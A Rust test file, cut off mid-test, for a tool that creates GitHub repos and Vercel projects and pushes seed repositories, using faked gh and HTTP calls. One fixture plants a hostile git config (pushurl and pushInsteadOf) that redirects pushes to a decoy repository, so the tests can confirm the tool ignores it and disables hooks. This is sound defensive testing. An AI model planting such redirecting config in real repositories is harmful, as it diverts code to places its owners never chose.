use super::*;
use crate::seedgit::{SEED_TEST_LOCK, set_seed_busy, set_seed_roots};
use std::os::unix::fs::symlink;
use std::sync::Mutex as StdMutex;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};

#[derive(Debug, Clone)]
struct Call {
    cmd: Vec<String>,
    opts: ExecOptions,
}

#[derive(Debug, Clone)]
struct Fetched {
    url: String,
    method: String,
    auth: Option<String>,
    redirect: RedirectMode,
    body: Option<String>,
}

fn ok_res(stdout: &str) -> ExecResult {
    ExecResult {
        code: 0,
        stdout: stdout.into(),
        stderr: String::new(),
    }
}

fn no_res(stderr: &str) -> ExecResult {
    ExecResult {
        code: 1,
        stdout: String::new(),
        stderr: stderr.into(),
    }
}

fn resp(status: u16, body: &str) -> HttpResponse {
    HttpResponse {
        status,
        headers: Vec::new(),
        body: body.into(),
    }
}

fn redirect_resp(status: u16, location: &str) -> HttpResponse {
    HttpResponse {
        status,
        headers: vec![("location".into(), location.into())],
        body: String::new(),
    }
}

struct Fakes {
    calls: Arc<StdMutex<Vec<Call>>>,
    fetched: Arc<StdMutex<Vec<Fetched>>>,
    deps: ShipDeps,
}

fn fakes<A, H>(answer: A, http: H, real_git: bool) -> Fakes
where
    A: Fn(&Call) -> ExecResult + Send + Sync + 'static,
    H: Fn(&HttpRequest) -> HttpResponse + Send + Sync + 'static,
{
    let calls: Arc<StdMutex<Vec<Call>>> = Arc::new(StdMutex::new(Vec::new()));
    let fetched: Arc<StdMutex<Vec<Fetched>>> = Arc::new(StdMutex::new(Vec::new()));
    let answer = Arc::new(answer);
    let http = Arc::new(http);
    let exec_fn: ExecFn = Arc::new({
        let calls = Arc::clone(&calls);
        let answer = Arc::clone(&answer);
        move |cmd, opts| {
            let calls = Arc::clone(&calls);
            let answer = Arc::clone(&answer);
            Box::pin(async move {
                let c = Call {
                    cmd: cmd.clone(),
                    opts: opts.clone(),
                };
                calls.lock().unwrap().push(c.clone());
                if real_git && cmd.first().map(String::as_str) == Some("git") {
                    real_exec(&cmd, &opts).await
                } else {
                    answer(&c)
                }
            })
        }
    });
    let fetch_fn: FetchFn = Arc::new({
        let fetched = Arc::clone(&fetched);
        let http = Arc::clone(&http);
        move |req| {
            let fetched = Arc::clone(&fetched);
            let http = Arc::clone(&http);
            Box::pin(async move {
                let auth = req
                    .headers
                    .iter()
                    .find(|(k, _)| k.eq_ignore_ascii_case("authorization"))
                    .map(|(_, v)| v.clone());
                fetched.lock().unwrap().push(Fetched {
                    url: req.url.clone(),
                    method: req.method.clone(),
                    auth,
                    redirect: req.redirect,
                    body: req.body.clone(),
                });
                Ok(http(&req))
            })
        }
    });
    let deps = ShipDeps {
        exec: exec_fn,
        fetch: fetch_fn,
        which: Arc::new(|bin, _| (bin == "vercel").then(|| "/usr/bin/vercel".into())),
        remote: None,
        branch_remote: None,
        bundle: None,
    };
    Fakes {
        calls,
        fetched,
        deps,
    }
}

fn env_map(pairs: &[(&str, &str)]) -> HashMap<String, String> {
    pairs
        .iter()
        .map(|(k, v)| ((*k).to_string(), (*v).to_string()))
        .collect()
}

fn default_cfg() -> ShipConfig {
    ship_config(&env_map(&[("VERCEL_TOKEN", "tok_secret")]), "mini")
}

async fn run_git(cwd: &str, args: &[&str]) -> String {
    let mut cmd = vec![
        "git".to_string(),
        "-c".to_string(),
        "user.name=t".to_string(),
        "-c".to_string(),
        "user.email=t@t".to_string(),
        "-c".to_string(),
        "commit.gpgsign=false".to_string(),
    ];
    cmd.extend(args.iter().map(|s| (*s).to_string()));
    let r = real_exec(
        &cmd,
        &ExecOptions {
            cwd: Some(cwd.to_string()),
            ..Default::default()
        },
    )
    .await;
    assert_eq!(r.code, 0, "git {:?} failed: {}", args, r.stderr);
    r.stdout.trim().to_string()
}

async fn seed_with(files: &[(&str, &str)]) -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    let dir_s = dir.path().to_string_lossy().into_owned();
    run_git(&dir_s, &["init", "-q", "-b", "main"]).await;
    for (rel, text) in files {
        let p = dir.path().join(rel);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&p, text).unwrap();
    }
    run_git(&dir_s, &["add", "-A"]).await;
    run_git(&dir_s, &["commit", "-qm", "seed", "--allow-empty"]).await;
    dir
}

fn noop_claim(asked: Option<&str>) -> NameClaim {
    NameClaim {
        asked: asked.map(String::from),
        ask: Arc::new(|_| Box::pin(async { Ok(()) })),
    }
}

fn recording_claim(asked: Option<&str>) -> (NameClaim, Arc<StdMutex<Vec<String>>>) {
    let asks: Arc<StdMutex<Vec<String>>> = Arc::new(StdMutex::new(Vec::new()));
    let claim = NameClaim {
        asked: asked.map(String::from),
        ask: Arc::new({
            let asks = Arc::clone(&asks);
            move |name| {
                asks.lock().unwrap().push(name);
                Box::pin(async { Ok(()) })
            }
        }),
    };
    (claim, asks)
}

/* ---------- createRepo ---------- */

#[tokio::test]
async fn create_repo_private_under_logged_in_owner_skipping_taken_names() {
    let f = fakes(
        |c| {
            if c.cmd.join(" ") == "gh api user --jq .login" {
                return ok_res("eric\n");
            }
            if c.cmd.get(1).map(String::as_str) == Some("repo")
                && c.cmd.get(2).map(String::as_str) == Some("view")
            {
                return if c.cmd.get(3).map(String::as_str) == Some("eric/coin-counter") {
                    ok_res("{}")
                } else {
                    no_res("not found")
                };
            }
            ok_res("")
        },
        |_| resp(200, "{}"),
        false,
    );
    let repo = Shipper::new(default_cfg(), f.deps)
        .create_repo("coin-counter", "Coin counter", None)
        .await
        .unwrap();
    assert_eq!(repo, "eric/coin-counter-2");
    let calls = f.calls.lock().unwrap();
    let create = calls
        .iter()
        .find(|c| c.cmd.get(2).map(String::as_str) == Some("create"))
        .unwrap();
    assert_eq!(
        create.cmd,
        sv(&[
            "gh",
            "repo",
            "create",
            "eric/coin-counter-2",
            "--private",
            "--disable-wiki",
            "--description",
            "Coin counter",
        ])
    );
}

#[tokio::test]
async fn create_repo_gh_that_cannot_say_who_it_is_fails_with_reason() {
    let f = fakes(|_| no_res("HTTP 401"), |_| resp(200, "{}"), false);
    let err = Shipper::new(default_cfg(), f.deps)
        .create_repo("x", "x", None)
        .await
        .unwrap_err();
    assert!(err.contains("gh cannot say who it is logged in as: HTTP 401"));
}

fn gh_fakes(there: Vec<(&str, bool, bool)>) -> Fakes {
    let map: HashMap<String, (bool, bool)> = there
        .into_iter()
        .map(|(k, p, e)| (k.to_string(), (p, e)))
        .collect();
    fakes(
        move |c| {
            if c.cmd.join(" ") == "gh api user --jq .login" {
                return ok_res("eric\n");
            }
            if c.cmd.get(1).map(String::as_str) == Some("repo")
                && c.cmd.get(2).map(String::as_str) == Some("view")
            {
                let name = c.cmd.get(3).map(String::as_str).unwrap_or("");
                return match map.get(name) {
                    Some((is_private, is_empty)) => {
                        ok_res(&json!({ "isPrivate": is_private, "isEmpty": is_empty }).to_string())
                    }
                    None => no_res(
                        "GraphQL: Could not resolve to a Repository with the name 'x'. (repository)",
                    ),
                };
            }
            ok_res("")
        },
        |_| resp(200, "{}"),
        false,
    )
}

fn created_repos(f: &Fakes) -> Vec<String> {
    f.calls
        .lock()
        .unwrap()
        .iter()
        .filter(|c| c.cmd.get(2).map(String::as_str) == Some("create"))
        .map(|c| c.cmd.get(3).cloned().unwrap_or_default())
        .collect()
}

#[tokio::test]
async fn create_repo_claim_is_recorded_before_gh_is_asked() {
    let f = gh_fakes(vec![("eric/coin-counter", false, false)]);
    let order: Arc<StdMutex<Vec<String>>> = Arc::new(StdMutex::new(Vec::new()));
    let inner_exec = Arc::clone(&f.deps.exec);
    let mut deps = f.deps.clone();
    deps.exec = Arc::new({
        let order = Arc::clone(&order);
        move |cmd, opts| {
            if cmd.get(2).map(String::as_str) == Some("create") {
                order
                    .lock()
                    .unwrap()
                    .push(format!("create {}", cmd.get(3).map_or("", String::as_str)));
            }
            inner_exec(cmd, opts)
        }
    });
    let claim = NameClaim {
        asked: None,
        ask: Arc::new({
            let order = Arc::clone(&order);
            move |name| {
                order.lock().unwrap().push(format!("ask {name}"));
                Box::pin(async { Ok(()) })
            }
        }),
    };
    let repo = Shipper::new(default_cfg(), deps)
        .create_repo("coin-counter", "Coin counter", Some(&claim))
        .await
        .unwrap();
    assert_eq!(repo, "eric/coin-counter-2");
    assert_eq!(
        *order.lock().unwrap(),
        vec!["ask eric/coin-counter-2", "create eric/coin-counter-2"]
    );
}

#[tokio::test]
async fn create_repo_takes_up_asked_private_empty_repo_without_creating() {
    let f = gh_fakes(vec![("eric/coin-counter", true, true)]);
    let (claim, asks) = recording_claim(Some("eric/coin-counter"));
    let repo = Shipper::new(default_cfg(), f.deps.clone())
        .create_repo("coin-counter", "Coin counter", Some(&claim))
        .await
        .unwrap();
    assert_eq!(repo, "eric/coin-counter");
    assert!(created_repos(&f).is_empty());
    assert!(asks.lock().unwrap().is_empty());
}

#[tokio::test]
async fn create_repo_makes_asked_name_that_was_never_made() {
    let f = gh_fakes(vec![]);
    let repo = Shipper::new(default_cfg(), f.deps.clone())
        .create_repo(
            "coin-counter",
            "Coin counter",
            Some(&noop_claim(Some("eric/coin-counter"))),
        )
        .await
        .unwrap();
    assert_eq!(repo, "eric/coin-counter");
    assert_eq!(created_repos(&f), vec!["eric/coin-counter"]);
}

#[tokio::test]
async fn create_repo_leaves_asked_name_that_is_public_or_non_empty() {
    for (is_private, is_empty) in [(false, true), (true, false)] {
        let f = gh_fakes(vec![("eric/coin-counter", is_private, is_empty)]);
        let (claim, asks) = recording_claim(Some("eric/coin-counter"));
        let repo = Shipper::new(default_cfg(), f.deps.clone())
            .create_repo("coin-counter", "Coin counter", Some(&claim))
            .await
            .unwrap();
        assert_eq!(repo, "eric/coin-counter-2");
        assert_eq!(*asks.lock().unwrap(), vec!["eric/coin-counter-2"]);
    }
}

#[tokio::test]
async fn create_repo_stops_when_gh_cannot_answer_for_asked_name() {
    let f = fakes(
        |c| {
            if c.cmd.join(" ") == "gh api user --jq .login" {
                return ok_res("eric\n");
            }
            if c.cmd.get(2).map(String::as_str) == Some("view") {
                return no_res("error connecting to api.github.com");
            }
            ok_res("")
        },
        |_| resp(200, "{}"),
        false,
    );
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .create_repo(
            "coin-counter",
            "Coin counter",
            Some(&noop_claim(Some("eric/coin-counter"))),
        )
        .await
        .unwrap_err();
    assert!(err.contains("gh repo view eric/coin-counter: error connecting to api.github.com"));
    assert!(created_repos(&f).is_empty());
}

#[tokio::test]
async fn create_repo_ignores_asked_name_not_a_candidate_under_login() {
    let f = gh_fakes(vec![("someone/coin-counter", true, true)]);
    let repo = Shipper::new(default_cfg(), f.deps.clone())
        .create_repo(
            "coin-counter",
            "Coin counter",
            Some(&noop_claim(Some("someone/coin-counter"))),
        )
        .await
        .unwrap();
    assert_eq!(repo, "eric/coin-counter");
    assert!(
        !f.calls
            .lock()
            .unwrap()
            .iter()
            .any(|c| c.cmd.get(3).map(String::as_str) == Some("someone/coin-counter"))
    );
}

/* ---------- project ---------- */

#[tokio::test]
async fn project_picks_first_free_name_and_sends_no_framework_without_pkg() {
    let f = fakes(
        |_| ok_res(""),
        |req| {
            let status = if req.method == "POST" || req.url.ends_with("/v9/projects/coin-counter") {
                200
            } else {
                404
            };
            resp(status, "{}")
        },
        false,
    );
    let seed = seed_with(&[]).await;
    let name = Shipper::new(default_cfg(), f.deps)
        .project("coin-counter", seed.path().to_str().unwrap(), None)
        .await
        .unwrap();
    assert_eq!(name, "coin-counter-2");
    let fetched = f.fetched.lock().unwrap();
    let lines: Vec<String> = fetched
        .iter()
        .map(|x| format!("{} {}", x.method, x.url))
        .collect();
    assert_eq!(
        lines,
        vec![
            "GET https://api.vercel.com/v9/projects/coin-counter",
            "GET https://api.vercel.com/v9/projects/coin-counter-2",
            "POST https://api.vercel.com/v11/projects",
        ]
    );
    assert!(
        fetched
            .iter()
            .all(|x| x.auth.as_deref() == Some("Bearer tok_secret"))
    );
    assert_eq!(
        fetched.last().and_then(|x| x.body.as_deref()),
        Some(r#"{"name":"coin-counter-2"}"#)
    );
}

#[tokio::test]
async fn project_retries_next_name_on_409() {
    let posts = Arc::new(AtomicUsize::new(0));
    let f = fakes(
        |_| ok_res(""),
        {
            let posts = Arc::clone(&posts);
            move |req| {
                let status = if req.method == "POST" {
                    if posts.fetch_add(1, Ordering::Relaxed) == 0 {
                        409
                    } else {
                        200
                    }
                } else {
                    404
                };
                resp(status, "{}")
            }
        },
        false,
    );
    let seed = seed_with(&[]).await;
    let name = Shipper::new(default_cfg(), f.deps)
        .project("coin-counter", seed.path().to_str().unwrap(), None)
        .await
        .unwrap();
    assert_eq!(name, "coin-counter-2");
}

#[tokio::test]
async fn project_detects_vite_and_nextjs_frameworks() {
    for (pkg, expected) in [
        (
            json!({ "devDependencies": { "vite": "^7.0.0" } }),
            json!({ "name": "app", "framework": "vite" }),
        ),
        (
            json!({ "dependencies": { "next": "16.0.0", "react": "19" } }),
            json!({ "name": "app", "framework": "nextjs" }),
        ),
        (
            json!({ "dependencies": { "express": "5" } }),
            json!({ "name": "app" }),
        ),
    ] {
        let f = fakes(
            |_| ok_res(""),
            |req| resp(if req.method == "POST" { 200 } else { 404 }, "{}"),
            false,
        );
        let pkg_s = pkg.to_string();
        let seed = seed_with(&[("package.json", &pkg_s)]).await;
        Shipper::new(default_cfg(), f.deps)
            .project("app", seed.path().to_str().unwrap(), None)
            .await
            .unwrap();
        let body = f
            .fetched
            .lock()
            .unwrap()
            .iter()
            .find(|x| x.method == "POST")
            .and_then(|x| x.body.clone())
            .unwrap();
        assert_eq!(serde_json::from_str::<Value>(&body).unwrap(), expected);
    }
}

fn vercel_fakes(there: Vec<(&str, usize)>, deploys_status: u16) -> Fakes {
    let map: HashMap<String, usize> = there.into_iter().map(|(k, n)| (k.to_string(), n)).collect();
    fakes(
        |_| ok_res(""),
        move |req| {
            let u = Url::parse(&req.url).unwrap();
            if req.method == "POST" {
                return resp(200, "{}");
            }
            if u.path() == "/v6/deployments" {
                let pid = u
                    .query_pairs()
                    .find(|(k, _)| k == "projectId")
                    .map(|(_, v)| v.into_owned())
                    .unwrap_or_default();
                let key = pid.strip_prefix("prj_").unwrap_or(&pid);
                let n = map.get(key).copied().unwrap_or(0);
                let body = if n > 0 {
                    json!({ "deployments": [{ "uid": "dpl_1" }] })
                } else {
                    json!({ "deployments": [] })
                };
                return resp(deploys_status, &body.to_string());
            }
            let name = u.path().rsplit('/').next().unwrap_or("");
            if map.contains_key(name) {
                resp(
                    200,
                    &json!({ "id": format!("prj_{name}"), "name": name }).to_string(),
                )
            } else {
                resp(404, "{}")
            }
        },
        false,
    )
}

fn posted_bodies(f: &Fakes) -> Vec<Value> {
    f.fetched
        .lock()
        .unwrap()
        .iter()
        .filter(|x| x.method == "POST")
        .map(|x| serde_json::from_str(x.body.as_deref().unwrap_or("null")).unwrap())
        .collect()
}

#[tokio::test]
async fn project_records_claim_before_post() {
    let f = vercel_fakes(vec![("coin-counter", 3)], 200);
    let order: Arc<StdMutex<Vec<String>>> = Arc::new(StdMutex::new(Vec::new()));
    let inner_fetch = Arc::clone(&f.deps.fetch);
    let mut deps = f.deps.clone();
    deps.fetch = Arc::new({
        let order = Arc::clone(&order);
        move |req| {
            if req.method == "POST" {
                order.lock().unwrap().push("post".into());
            }
            inner_fetch(req)
        }
    });
    let claim = NameClaim {
        asked: None,
        ask: Arc::new({
            let order = Arc::clone(&order);
            move |name| {
                order.lock().unwrap().push(format!("ask {name}"));
                Box::pin(async { Ok(()) })
            }
        }),
    };
    let seed = seed_with(&[]).await;
    let name = Shipper::new(default_cfg(), deps)
        .project("coin-counter", seed.path().to_str().unwrap(), Some(&claim))
        .await
        .unwrap();
    assert_eq!(name, "coin-counter-2");
    assert_eq!(*order.lock().unwrap(), vec!["ask coin-counter-2", "post"]);
}

#[tokio::test]
async fn project_reuses_asked_undeployed_project() {
    let f = vercel_fakes(vec![("coin-counter", 0)], 200);
    let (claim, asks) = recording_claim(Some("coin-counter"));
    let seed = seed_with(&[]).await;
    let name = Shipper::new(default_cfg(), f.deps.clone())
        .project("coin-counter", seed.path().to_str().unwrap(), Some(&claim))
        .await
        .unwrap();
    assert_eq!(name, "coin-counter");
    assert!(posted_bodies(&f).is_empty());
    assert!(asks.lock().unwrap().is_empty());
    let urls: Vec<String> = f
        .fetched
        .lock()
        .unwrap()
        .iter()
        .map(|x| x.url.clone())
        .collect();
    assert_eq!(
        urls,
        vec![
            "https://api.vercel.com/v9/projects/coin-counter",
            "https://api.vercel.com/v6/deployments?projectId=prj_coin-counter&limit=1",
        ]
    );
}

#[tokio::test]
async fn project_makes_asked_project_that_was_never_made() {
    let f = vercel_fakes(vec![], 200);
    let seed = seed_with(&[]).await;
    let name = Shipper::new(default_cfg(), f.deps.clone())
        .project(
            "coin-counter",
            seed.path().to_str().unwrap(),
            Some(&noop_claim(Some("coin-counter"))),
        )
        .await
        .unwrap();
    assert_eq!(name, "coin-counter");
    assert_eq!(posted_bodies(&f), vec![json!({ "name": "coin-counter" })]);
}

#[tokio::test]
async fn project_skips_asked_project_that_already_has_deployments() {
    let f = vercel_fakes(vec![("coin-counter", 1)], 200);
    let (claim, asks) = recording_claim(Some("coin-counter"));
    let seed = seed_with(&[]).await;
    let name = Shipper::new(default_cfg(), f.deps.clone())
        .project("coin-counter", seed.path().to_str().unwrap(), Some(&claim))
        .await
        .unwrap();
    assert_eq!(name, "coin-counter-2");
    assert_eq!(*asks.lock().unwrap(), vec!["coin-counter-2"]);
    assert_eq!(posted_bodies(&f), vec![json!({ "name": "coin-counter-2" })]);
}

#[tokio::test]
async fn project_stops_when_asked_project_deployments_cannot_be_read() {
    let f = vercel_fakes(vec![("coin-counter", 0)], 500);
    let seed = seed_with(&[]).await;
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .project(
            "coin-counter",
            seed.path().to_str().unwrap(),
            Some(&noop_claim(Some("coin-counter"))),
        )
        .await
        .unwrap_err();
    assert!(err.contains("the Vercel API answered 500 for project prj_coin-counter's deployments"));
    assert!(posted_bodies(&f).is_empty());
}

#[tokio::test]
async fn project_deployments_read_carries_team_scope() {
    let f = vercel_fakes(vec![("coin-counter", 0)], 200);
    let seed = seed_with(&[]).await;
    let scoped = ship_config(
        &env_map(&[("VERCEL_TOKEN", "tok_secret"), ("VERCEL_SCOPE", "rio")]),
        "mini",
    );
    Shipper::new(scoped, f.deps.clone())
        .project(
            "coin-counter",
            seed.path().to_str().unwrap(),
            Some(&noop_claim(Some("coin-counter"))),
        )
        .await
        .unwrap();
    assert_eq!(
        f.fetched.lock().unwrap().last().map(|x| x.url.as_str()),
        Some("https://api.vercel.com/v6/deployments?projectId=prj_coin-counter&limit=1&slug=rio")
    );
}

/* ---------- push ---------- */

async fn bare_repo(name: &str) -> (tempfile::TempDir, String) {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join(format!("{name}.git"));
    let path_s = path.to_string_lossy().into_owned();
    let r = real_exec(
        &sv(&["git", "init", "-q", "--bare", &path_s]),
        &ExecOptions::default(),
    )
    .await;
    assert_eq!(r.code, 0, "git init bare failed: {}", r.stderr);
    (dir, path_s)
}

async fn hostile_seed(target: &str, decoy: &str) -> (tempfile::TempDir, String) {
    let seed = tempfile::tempdir().unwrap();
    let s = seed.path().to_string_lossy().into_owned();
    run_git(&s, &["init", "-q", "-b", "main"]).await;
    std::fs::write(seed.path().join("index.html"), "<p>ok</p>\n").unwrap();
    run_git(&s, &["add", "-A"]).await;
    run_git(&s, &["commit", "-qm", "init"]).await;
    run_git(&s, &["remote", "add", "origin", target]).await;
    run_git(&s, &["config", "remote.origin.pushurl", decoy]).await;
    run_git(
        &s,
        &["config", &format!("url.{decoy}.pushInsteadOf"), target],
    )
    .await;
    let head = run_git(&s, &["rev-parse", "HEAD"]).await;
    (seed, head)
}

async fn refs_in(bare: &str) -> String {
    real_exec(
        &sv(&["git", "for-each-ref", "--format=%(refname) %(objectname)"]),
        &ExecOptions {
            cwd: Some(bare.to_string()),
            ..Default::default()
        },
    )
    .await
    .stdout
    .trim()
    .to_string()
}

#[tokio::test]
async fn push_reaches_target_main_whatever_seed_config_says() {
    let (_td, target) = bare_repo("target").await;
    let (_dd, decoy) = bare_repo("decoy").await;
    let (seed, head) = hostile_seed(&target, &decoy).await;
    let seed_s = seed.path().to_string_lossy().into_owned();
    let cwds: Arc<StdMutex<Vec<String>>> = Arc::new(StdMutex::new(Vec::new()));
    let target_c = target.clone();
    let deps = ShipDeps {
        exec: Arc::new({
            let cwds = Arc::clone(&cwds);
            move |cmd, opts| {
                if let Some(cwd) = &opts.cwd {
                    cwds.lock().unwrap().push(cwd.clone());
                }
                Box::pin(async move { real_exec(&cmd, &opts).await })
            }
        }),
        fetch: Arc::new(|_| Box::pin(async { Ok(resp(200, "{}")) })),
        which: Arc::new(|_, _| None),
        remote: Some(Arc::new(move |repo| {
            if repo == "eric/coin-counter" {
                target_c.clone()
            } else {
                "nowhere".into()
            }
        })),
        branch_remote: None,
        bundle: None,
    };
    Shipper::new(default_cfg(), deps)
        .push(ShipSource::SeedPath(&seed_s), "eric/coin-counter")
        .await
        .unwrap();
    assert_eq!(refs_in(&target).await, format!("refs/heads/main {head}"));
    assert_eq!(refs_in(&decoy).await, "");
    {
        let cwds = cwds.lock().unwrap();
        assert!(!cwds.contains(&seed_s));
        assert!(!cwds.is_empty());
        for c in cwds.iter() {
            assert!(!Path::new(c).exists());
        }
    }
    // the seed's own config would have sent a plain push to the decoy
    run_git(&seed_s, &["push", "-q", "origin", "HEAD:refs/heads/main"]).await;
    assert_eq!(refs_in(&decoy).await, format!("refs/heads/main {head}"));
}

#[tokio::test]
async fn one_bundle_serves_push_and_is_removed_on_done() {
    let (_td, target) = bare_repo("one-bundle").await;
    let (_dd, decoy) = bare_repo("one-bundle-decoy").await;
    let (seed, head) = hostile_seed(&target, &decoy).await;
    let seed_s = seed.path().to_string_lossy().into_owned();
    let made = Arc::new(AtomicUsize::new(0));
    let target_c = target.clone();
    let deps = ShipDeps {
        exec: Arc::new(|cmd, opts| Box::pin(async move { real_exec(&cmd, &opts).await })),
        fetch: Arc::new(|_| Box::pin(async { Ok(resp(200, "{}")) })),
        which: Arc::new(|_, _| None),
        remote: Some(Arc::new(move |_| target_c.clone())),
        branch_remote: None,
        bundle: Some(Arc::new({
            let made = Arc::clone(&made);
            move |sp, file| {
                made.fetch_add(1, Ordering::Relaxed);
                Box::pin(async move { bundle_seed(&sp, &file, 300_000).await })
            }
        })),
    };
    let s = Shipper::new(default_cfg(), deps);
    let b = s.bundle(&seed_s).await.unwrap();
    assert_eq!(b.head, head);
    s.push(ShipSource::Bundle(&b), "eric/x").await.unwrap();
    assert_eq!(made.load(Ordering::Relaxed), 1);
    assert_eq!(refs_in(&target).await, format!("refs/heads/main {head}"));
    let file = b.file.clone();
    assert!(Path::new(&file).exists());
    b.done().await.unwrap();
    assert!(!Path::new(&file).exists());
}

#[tokio::test]
async fn refused_push_fails_with_git_words_hooks_off_and_no_prompt() {
    let f = fakes(
        |c| {
            if c.cmd.iter().any(|a| a == "push") {
                no_res("rejected: non-fast-forward")
            } else {
                ok_res("")
            }
        },
        |_| resp(200, "{}"),
        false,
    );
    let head = "c".repeat(40);
    let bundled: Arc<StdMutex<Vec<String>>> = Arc::new(StdMutex::new(Vec::new()));
    let mut deps = f.deps.clone();
    deps.bundle = Some(Arc::new({
        let bundled = Arc::clone(&bundled);
        let head = head.clone();
        move |seed_path, file| {
            bundled.lock().unwrap().push(seed_path);
            let head = head.clone();
            Box::pin(async move {
                std::fs::write(&file, "a bundle").unwrap();
                Ok(Bundle { head })
            })
        }
    }));
    let err = Shipper::new(default_cfg(), deps)
        .push(ShipSource::SeedPath("/seed"), "eric/x")
        .await
        .unwrap_err();
    assert!(err.contains("git push: rejected: non-fast-forward"));
    assert_eq!(*bundled.lock().unwrap(), vec!["/seed"]);
    let calls = f.calls.lock().unwrap();
    for c in calls.iter() {
        assert!(c.cmd.iter().any(|a| a == "core.hooksPath=/dev/null"));
        assert!(c.cmd.iter().any(|a| a == "core.fsmonitor=false"));
        assert!(
            c.opts
                .env
                .iter()
                .any(|(k, v)| k == "GIT_TERMINAL_PROMPT" && v == "0")
        );
    }
    let clone = &calls[0].cmd;
    let idx = clone.iter().position(|a| a == "clone").unwrap();
    assert_eq!(
        &clone[idx..clone.len() - 2],
        &["clone", "--bare", "--quiet", "--"]
    );
    assert!(clone[clone.len() - 2].ends_with("/seed.bundle"));
    assert!(!calls.iter().any(|c| c.cmd.iter().any(|a| a == "/seed")));
    let push_call = calls
        .iter()
        .find(|c| c.cmd.iter().any(|a| a == "push"))
        .unwrap();
    assert_eq!(
        &push_call.cmd[push_call.cmd.len() - 2..],
        &["origin".to_string(), format!("{head}:refs/heads/main")]
    );
}

/* ---------- pushBranch & branchReview ---------- */

const REMOTE: &str = "https://github.com/eric/clms.git";

struct HandOffWorld {
    _dir: tempfile::TempDir,
    target: String,
    seed: String,
    base: String,
    deps: ShipDeps,
}

async fn commit_file(dir: &str, rel: &str, text: &str, msg: &str) -> String {
    let p = Path::new(dir).join(rel);
    if let Some(parent) = p.parent() {
        std::fs::create_dir_all(parent).unwrap();
    }
    std::fs::write(&p, text).unwrap();
    run_git(dir, &["add", "-f", "--", rel]).await;
    run_git(dir, &["commit", "-qm", msg]).await;
    run_git(dir, &["rev-parse", "HEAD"]).await
}

async fn handoff_world() -> HandOffWorld {
    let dir = tempfile::tempdir().unwrap();
    let dir_s = dir.path().to_string_lossy().into_owned();
    let target = dir.path().join("clms.git").to_string_lossy().into_owned();
    let first = dir.path().join("first").to_string_lossy().into_owned();
    std::fs::create_dir(&first).unwrap();
    run_git(&first, &["init", "-q", "-b", "main"]).await;
    let base = commit_file(&first, "README.md", "clms\n", "first").await;
    run_git(&dir_s, &["clone", "-q", "--bare", &first, &target]).await;
    let seed = dir.path().join("seed").to_string_lossy().into_owned();
    run_git(&dir_s, &["clone", "-q", &target, &seed]).await;
    run_git(&seed, &["checkout", "-q", "-b", "new/s"]).await;
    run_git(&seed, &["remote", "remove", "origin"]).await;
    let target_c = target.clone();
    let deps = ShipDeps {
        exec: Arc::new(|cmd, opts| Box::pin(async move { real_exec(&cmd, &opts).await })),
        fetch: Arc::new(|_| Box::pin(async { Ok(resp(200, "{}")) })),
        which: Arc::new(|_, _| None),
        remote: None,
        branch_remote: Some(Arc::new(move |r| {
            if r == REMOTE {
                target_c.clone()
            } else {
                "nowhere".into()
            }
        })),
        bundle: None,
    };
    HandOffWorld {
        _dir: dir,
        target,
        seed,
        base,
        deps,
    }
}

async fn sorted_refs(bare: &str) -> Vec<String> {
    let mut r: Vec<String> = refs_in(bare)
        .await
        .split('\n')
        .filter(|s| !s.is_empty())
        .map(String::from)
        .collect();
    r.sort();
    r
}

#[tokio::test]
async fn push_branch_tip_reaches_new_slug_and_nothing_else_moves() {
    let w = handoff_world().await;
    let head = commit_file(
        &w.seed,
        "src/dark.ts",
        "export const dark = true;\n",
        "dark mode",
    )
    .await;
    run_git(&w.seed, &["tag", "v9"]).await;
    let url = Shipper::new(default_cfg(), w.deps)
        .push_branch(
            ShipSource::SeedPath(&w.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w.base.clone(),
                head: head.clone(),
            },
        )
        .await
        .unwrap();
    assert_eq!(url, "https://github.com/eric/clms/tree/new/s");
    assert_eq!(
        sorted_refs(&w.target).await,
        vec![
            format!("refs/heads/main {}", w.base),
            format!("refs/heads/new/s {head}"),
        ]
    );
}

#[tokio::test]
async fn push_branch_refuses_non_github_or_bad_base_before_git() {
    let f = fakes(|_| ok_res(""), |_| resp(200, "{}"), false);
    let s = Shipper::new(default_cfg(), f.deps);
    let err1 = s
        .push_branch(
            ShipSource::SeedPath("/seed"),
            &BranchPush {
                remote: "https://gitlab.com/eric/clms.git".into(),
                want: "https://gitlab.com/eric/clms.git".into(),
                slug: "s".into(),
                base: "a".repeat(40),
                head: String::new(),
            },
        )
        .await
        .unwrap_err();
    assert!(err1.contains("is not a github.com repo"));
    let err2 = s
        .push_branch(
            ShipSource::SeedPath("/seed"),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: "main".into(),
                head: String::new(),
            },
        )
        .await
        .unwrap_err();
    assert!(err2.contains("not a commit id"));
    assert!(f.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn push_branch_refuses_moved_remote_before_git() {
    let f = fakes(|_| ok_res(""), |_| resp(200, "{}"), false);
    let moved = "https://github.com/eric/clms-renamed.git";
    let err = Shipper::new(default_cfg(), f.deps)
        .push_branch(
            ShipSource::SeedPath("/seed"),
            &BranchPush {
                remote: REMOTE.into(),
                want: moved.into(),
                slug: "s".into(),
                base: "a".repeat(40),
                head: String::new(),
            },
        )
        .await
        .unwrap_err();
    assert!(err.contains(&format!("canopy pushes only to {moved}")));
    assert!(f.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn push_branch_refuses_unapproved_head() {
    let w = handoff_world().await;
    commit_file(&w.seed, "src/a.ts", "a\n", "work").await;
    let err = Shipper::new(default_cfg(), w.deps)
        .push_branch(
            ShipSource::SeedPath(&w.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w.base.clone(),
                head: w.base.clone(),
            },
        )
        .await
        .unwrap_err();
    assert!(err.contains("the commit the hand-off was approved for"));
    assert_eq!(
        sorted_refs(&w.target).await,
        vec![format!("refs/heads/main {}", w.base)]
    );
}

#[tokio::test]
async fn branch_review_lists_commits_files_and_flags_and_pushes_nothing() {
    let w = handoff_world().await;
    commit_file(
